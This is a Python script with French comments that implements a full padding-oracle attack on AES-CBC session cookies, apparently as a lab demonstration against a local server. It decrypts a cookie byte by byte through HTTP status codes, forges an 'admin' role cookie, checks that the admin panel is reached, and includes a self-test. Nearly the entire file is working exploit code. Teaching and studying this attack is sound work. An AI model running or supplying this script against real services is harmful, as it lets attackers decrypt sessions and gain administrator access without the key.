"""
Attaque par oracle de padding sur AES-CBC.

Entree : un cookie cible (base64 de IV||chiffre) et l'URL de l'oracle.
Pas de cle.

L'attaque se fait en deux temps :

  1. DECHIFFREMENT  -- octet par octet, bloc par bloc, en ne lisant que la
     reponse de l'oracle (padding valide / invalide). On recupere d'abord
     l'octet intermediaire I = D_K(C) de chaque bloc, puis le clair
     P = I XOR (bloc precedent).

  2. FORGE  -- une fois les octets intermediaires d'un bloc connus, on
     fabrique un bloc precedent C' tel que I XOR C' = texte_choisi. On s'en
     sert pour construire un cookie qui dechiffre en "user=admin&role=admin".

Rappel du CBC en dechiffrement, pour un bloc i :
    P_i = D_K(C_i) XOR C_{i-1}         (C_0 = IV)
En jouant sur les octets de C_{i-1}, l'attaquant controle l'entree de la
verification de padding sans toucher a la cle. C'est tout le levier.

Usage :
    python padding_oracle.py --url http://127.0.0.1:5000 --cookie <base64>
    python padding_oracle.py --url http://127.0.0.1:5000 --self-test
"""

from __future__ import annotations

import argparse
import base64
import sys
import time

import requests

BLOCK = 16


# --------------------------------------------------------------------------- #
#  L'oracle, vu de l'attaquant                                                 #
# --------------------------------------------------------------------------- #
class Oracle:
    """Enveloppe une requete HTTP. renvoie True si le padding est VALIDE.

    Cote serveur vulnerable :
        padding invalide -> 403        -> False
        padding valide   -> 200        -> True
    Cote serveur corrige : le tag echoue toujours -> 400 -> toujours False,
    donc l'attaque ne progresse jamais (c'est le but de la demonstration).
    """

    def __init__(self, url: str):
        self.url = url.rstrip("/") + "/"
        self.session = requests.Session()
        self.queries = 0

    def valid_padding(self, blob: bytes) -> bool:
        self.queries += 1
        cookie = base64.urlsafe_b64encode(blob).decode()
        r = self.session.get(self.url, params={"session": cookie})
        # Le seul signal utilise : padding valide <=> HTTP 200.
        return r.status_code == 200


# --------------------------------------------------------------------------- #
#  Dechiffrement d'un bloc                                                     #
# --------------------------------------------------------------------------- #
def recover_block_intermediate(
    oracle: Oracle, prev: bytes, target: bytes, on_byte=None
) -> bytearray:
    """Recupere les 16 octets intermediaires I = D_K(target) d'un bloc.

    `prev` est le vrai bloc precedent (IV ou C_{i-1}), utilise seulement pour
    convertir I en clair cote appelant. Ici on fabrique un faux bloc
    precedent `forged` et on force, pour chaque position, le padding a prendre
    la valeur pad = 1, 2, ... 16.

    Relation cle : si, en envoyant (forged || target), le padding est valide
    avec forged[k] choisi, alors
        I[k] = forged[k] XOR pad
    """
    inter = bytearray(BLOCK)

    for pad in range(1, BLOCK + 1):
        pos = BLOCK - pad  # on resout de droite a gauche
        forged = bytearray(BLOCK)

        # Fige les octets deja trouves pour qu'ils affichent la valeur pad.
        for j in range(pos + 1, BLOCK):
            forged[j] = inter[j] ^ pad

        found = False
        for guess in range(256):
            forged[pos] = guess
            if not oracle.valid_padding(bytes(forged) + target):
                continue

            # Cas du dernier octet (pad == 1) : faux positif possible si le
            # clair reel avait deja un 0x02 0x02... On confirme en perturbant
            # l'avant-dernier octet ; un vrai 0x01 reste valide.
            if pad == 1:
                probe = bytearray(forged)
                probe[pos - 1] ^= 0xFF
                if not oracle.valid_padding(bytes(probe) + target):
                    continue  # c'etait un faux positif, on continue a chercher

            inter[pos] = guess ^ pad
            found = True
            break

        if not found:
            raise RuntimeError(
                f"octet non trouve (pad={pad}, position {pos}) : oracle muet ?"
            )

        if on_byte is not None:
            plain_byte = inter[pos] ^ prev[pos]
            on_byte(pos, plain_byte)

    return inter


def decrypt(oracle: Oracle, blob: bytes, verbose: bool = True) -> bytes:
    """Dechiffre IV||C1||C2||... entierement via l'oracle."""
    iv, ct = blob[:BLOCK], blob[BLOCK:]
    blocks = [ct[i : i + BLOCK] for i in range(0, len(ct), BLOCK)]
    prev_blocks = [iv] + blocks[:-1]

    recovered = bytearray(len(ct))

    for bi, (prev, target) in enumerate(zip(prev_blocks, blocks)):
        if verbose:
            print(f"\n[*] bloc {bi + 1}/{len(blocks)}")
        partial = bytearray(b"." * BLOCK)

        def show(pos, byte, _bi=bi, _partial=partial):
            _partial[pos] = byte
            shown = "".join(chr(c) if 32 <= c < 127 else "." for c in _partial)
            print(f"    bloc {_bi + 1:>2} : [{shown}]   ({oracle.queries} requetes)")

        inter = recover_block_intermediate(
            oracle, prev, target, on_byte=show if verbose else None
        )
        for k in range(BLOCK):
            recovered[bi * BLOCK + k] = inter[k] ^ prev[k]

    return bytes(recovered)


# --------------------------------------------------------------------------- #
#  Forge d'un cookie admin                                                     #
# --------------------------------------------------------------------------- #
def forge(oracle: Oracle, target_plaintext: bytes, verbose: bool = True) -> bytes:
    """Fabrique IV||C qui dechiffre en `target_plaintext` (deja padde).

    Methode classique dite "CBC a rebours" : on part d'un dernier bloc de
    chiffre arbitraire, on recupere ses octets intermediaires via l'oracle,
    puis on calcule le bloc precedent qui donne le clair voulu. On remonte
    bloc par bloc jusqu'a l'IV.
    """
    assert len(target_plaintext) % BLOCK == 0
    p_blocks = [
        target_plaintext[i : i + BLOCK]
        for i in range(0, len(target_plaintext), BLOCK)
    ]

    # Dernier bloc de chiffre : arbitraire.
    current = bytes(BLOCK)  # 16 octets nuls
    chain = [current]

    for idx in range(len(p_blocks) - 1, -1, -1):
        if verbose:
            print(f"\n[*] forge du bloc {idx + 1}/{len(p_blocks)}")
        inter = recover_block_intermediate(oracle, bytes(BLOCK), current)
        prev = bytes(inter[k] ^ p_blocks[idx][k] for k in range(BLOCK))
        chain.insert(0, prev)
        current = prev

    return b"".join(chain)  # IV || C1 || ... || Cn


# --------------------------------------------------------------------------- #
#  Programme principal                                                         #
# --------------------------------------------------------------------------- #
def pkcs7_pad(data: bytes) -> bytes:
    pad_len = BLOCK - (len(data) % BLOCK)
    return data + bytes([pad_len]) * pad_len


def pkcs7_strip(data: bytes) -> bytes:
    """Retire un remplissage PKCS#7 pour l'affichage. Tolerant : si le
    remplissage est incoherent, renvoie les octets tels quels. L'attaque
    n'a pas besoin de la cle pour ca."""
    if data and 1 <= data[-1] <= BLOCK and data[-data[-1]:] == bytes([data[-1]]) * data[-1]:
        return data[: -data[-1]]
    return data


def run(url: str, cookie_b64: str) -> None:
    oracle = Oracle(url)
    blob = base64.urlsafe_b64decode(cookie_b64)
    print("=" * 64)
    print(" ATTAQUE PAR ORACLE DE PADDING -- AES-CBC")
    print("=" * 64)
    print(f" oracle   : {url}")
    print(f" cookie   : {cookie_b64}")
    print(f" longueur : {len(blob)} octets  "
          f"({len(blob) // BLOCK} blocs, IV compris)")

    # --- 1. dechiffrement ---
    print("\n[1] DECHIFFREMENT du cookie cible (octet par octet)")
    t0 = time.time()
    try:
        recovered = decrypt(oracle, blob)
    except RuntimeError as exc:
        # Aucun octet ne valide : l'oracle ne distingue plus padding bon et
        # mauvais. C'est exactement ce qui arrive face a AES-GCM (AEAD).
        print(f"\n[!] attaque bloquee : {exc}")
        print(f"[!] {oracle.queries} requetes, aucun octet recupere.")
        print("\n" + "=" * 64)
        print(" RESULTAT : pas d'oracle exploitable -- l'attaque echoue.")
        print(" (comportement attendu face a un mode authentifie comme GCM.)")
        print("=" * 64)
        sys.exit(2)
    dt = time.time() - t0
    shown = pkcs7_strip(recovered)
    print("\n[+] clair recupere :")
    print(f"      {shown!r}")
    print(f"[+] {oracle.queries} requetes, {dt:.1f} s "
          f"(et non 2^128 : l'oracle rend l'attaque lineaire)")

    # --- 2. forge admin ---
    print("\n[2] FORGE d'un cookie admin")
    target = pkcs7_pad(b"user=admin&role=admin")
    q_before = oracle.queries
    forged = forge(oracle, target)
    forged_b64 = base64.urlsafe_b64encode(forged).decode()
    print(f"\n[+] cookie forge ({oracle.queries - q_before} requetes de plus) :")
    print(f"      {forged_b64}")

    # --- 3. verification ---
    print("\n[3] VERIFICATION : on presente le cookie forge a GET /")
    r = requests.get(url.rstrip("/") + "/", params={"session": forged_b64})
    # Le serveur rend une page ; le marqueur "ADMIN PANEL" n'apparait que si le
    # cookie a ete reconnu avec le role admin.
    is_admin = r.status_code == 200 and "ADMIN PANEL" in r.text
    print(f"      HTTP {r.status_code}  "
          f"({'panneau admin servi' if is_admin else 'pas de panneau admin'})")
    ok = is_admin
    print("\n" + "=" * 64)
    if ok:
        print(" RESULTAT : cookie admin accepte -- ADMIN PANEL atteint.")
    else:
        print(" RESULTAT : pas de progression (serveur sans oracle ?).")
    print(f" total : {oracle.queries} requetes a l'oracle.")
    print("=" * 64)
    sys.exit(0 if ok else 1)


def self_test() -> None:
    """Teste l'attaque en local sans serveur (oracle en memoire).

    Sert a verifier la logique de l'attaque toute seule. Le vrai scenario
    passe par HTTP (voir run()).
    """
    import os

    # Le self-test (et lui seul) emprunte les primitives du serveur pour
    # jouer l'oracle en memoire. L'attaque reelle, elle, ne connait rien du
    # serveur a part ses reponses HTTP.
    _app = os.path.join(os.path.dirname(__file__), "..", "app")
    sys.path.insert(0, os.path.abspath(_app))
    from crypto_utils import BadPadding, cbc_decrypt, cbc_encrypt, pkcs7_unpad

    key = os.urandom(16)
    secret = b"user=guest&role=user"
    blob = cbc_encrypt(key, secret)

    class MemOracle(Oracle):
        def __init__(self):
            self.queries = 0

        def valid_padding(self, data: bytes) -> bool:
            self.queries += 1
            try:
                cbc_decrypt(key, data)
                return True
            except BadPadding:
                return False
            except Exception:
                return False

    oracle = MemOracle()
    recovered = decrypt(oracle, blob, verbose=False)
    got = pkcs7_unpad(recovered)
    assert got == secret, (got, secret)
    print(f"[self-test] dechiffrement OK : {got!r} ({oracle.queries} requetes)")

    target = pkcs7_pad(b"user=admin&role=admin")
    forged = forge(oracle, target, verbose=False)
    assert cbc_decrypt(key, forged) == b"user=admin&role=admin"
    print(f"[self-test] forge OK : cookie -> b'user=admin&role=admin'")
    print("[self-test] SUCCES")


def main() -> None:
    ap = argparse.ArgumentParser(description="Oracle de padding sur AES-CBC")
    ap.add_argument("--url", default="http://127.0.0.1:5000", help="URL de l'oracle")
    ap.add_argument("--cookie", help="cookie cible (base64 de IV||chiffre)")
    ap.add_argument(
        "--login",
        metavar="USER",
        help="se connecter d'abord via POST /login pour obtenir un cookie user",
    )
    ap.add_argument("--self-test", action="store_true", help="test local sans serveur")
    args = ap.parse_args()

    if args.self_test:
        self_test()
        return

    cookie = args.cookie
    if args.login:
        # L'attaquant possede un compte ordinaire : il recupere son propre
        # cookie (role=user) puis cherche a le transformer en role=admin.
        r = requests.post(url_join(args.url, "login"), json={"username": args.login})
        cookie = r.json()["session"]
        print(f"[login] cookie user obtenu pour '{args.login}' : {cookie}")
    if not cookie:
        ap.error("fournir --cookie ou --login USER, ou utiliser --self-test")
    run(args.url, cookie)


def url_join(base: str, path: str) -> str:
    return base.rstrip("/") + "/" + path.lstrip("/")


if __name__ == "__main__":
    main()
